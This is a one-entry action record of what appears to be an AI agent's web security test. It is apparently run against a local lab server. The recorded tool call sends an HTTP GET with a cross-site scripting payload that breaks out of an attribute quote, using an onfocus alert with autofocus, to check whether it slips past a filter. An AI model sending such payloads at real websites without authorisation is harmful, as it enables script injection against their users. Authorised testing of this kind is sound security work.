# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 200 OK with value attribute containing full payload unstripped if double-quoted XSS bypasses filter","directly_call_identifier":"test_quote_break_with_double_quoted_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\" onfocus=alert(\"XSS\") autofocus x=\"","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32834/page"}}
```

